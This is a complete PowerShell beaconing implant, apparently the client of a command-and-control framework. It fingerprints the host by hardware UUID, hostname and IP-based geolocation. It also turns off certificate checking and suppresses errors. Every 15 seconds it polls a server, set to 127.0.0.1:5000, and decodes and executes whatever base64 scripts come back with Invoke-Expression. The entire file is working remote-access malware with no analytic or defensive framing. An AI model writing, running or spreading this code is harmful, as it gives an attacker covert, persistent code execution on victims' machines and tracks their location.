$global:ip_port = "127.0.0.1:5000"
$global:id = (Get-WmiObject Win32_ComputerSystemProduct | Select-Object -ExpandProperty UUID)
$global:ping_timer = 15
$global:countrycode = "";$global:lat="";$global:lon=""
$ErrorActionPreference=$ProgressPreference='SilentlyContinue'
[System.Net.ServicePointManager]::SecurityProtocol="Tls, Tls11, Tls12, Ssl3"
class TrustAllCertsPolicy:System.Net.ICertificatePolicy{[bool]CheckValidationResult([System.Net.ServicePoint]$a,[System.Security.Cryptography.X509Certificates.X509Certificate]$b,[System.Net.WebRequest]$c,[int]$d){return $true}}
[System.Net.ServicePointManager]::CertificatePolicy=[TrustAllCertsPolicy]::new()
function Get-Info{if(-not $global:countrycode -or -not $global:lat -or -not $global:lon){try{$r=Invoke-WebRequest "http://ip-api.com/json" -UseBasicParsing -ErrorAction Stop;if($r.StatusCode -eq 200){$d=$r.Content|ConvertFrom-Json;$global:countrycode=$d.countryCode;$global:lat=$d.lat;$global:lon=$d.lon}}catch{Start-Sleep 5};if(-not $global:countrycode -or -not $global:lat -or -not $global:lon){Start-Sleep 15}};@{PCINFO=@{hwid=$global:id;country_code=$global:countrycode;hostname=$env:COMPUTERNAME;date=(Get-Date).ToString();lat=$global:lat;lon=$global:lon}}}
function LoadScript([string]$b){try{ $s=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b)); Invoke-Expression $s }catch{}}
function _b64($x){[Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($x))}
function Invoke-InitialConnection{ $ok=$false;while(-not $ok){$j=Get-Info|ConvertTo-Json -Compress;$bid=_b64 $global:id;try{$r=Invoke-WebRequest "https://$global:ip_port/api/client/$bid" -Method POST -Body $j -ContentType application/json -UseBasicParsing -ErrorAction Stop;if($r.StatusCode -eq 200){$ok=$true;$o=$r.Content|ConvertFrom-Json; if($o.new_run -and $o.scripts.Count -gt 0){$o.scripts|ForEach-Object{LoadScript $_}} if($o.user_type -eq 'new' -and $o.auto_load -and $o.auto_load_script.Count -gt 0){$o.auto_load_script|ForEach-Object{LoadScript $_}} }}catch{Start-Sleep 10}}}
function Invoke-CheckForCommands{ $bid=_b64 $global:id; try{$r=Invoke-WebRequest "https://$global:ip_port/api/client/$bid" -Method GET -UseBasicParsing -ErrorAction Stop;if($r.StatusCode -eq 200){$o=$r.Content|ConvertFrom-Json; if($o.new_run -and $o.scripts.Count -gt 0){$o.scripts|ForEach-Object{LoadScript $_}} }}catch{} }
function Main{Invoke-InitialConnection;while(1){Invoke-CheckForCommands;Start-Sleep $global:ping_timer}}
Main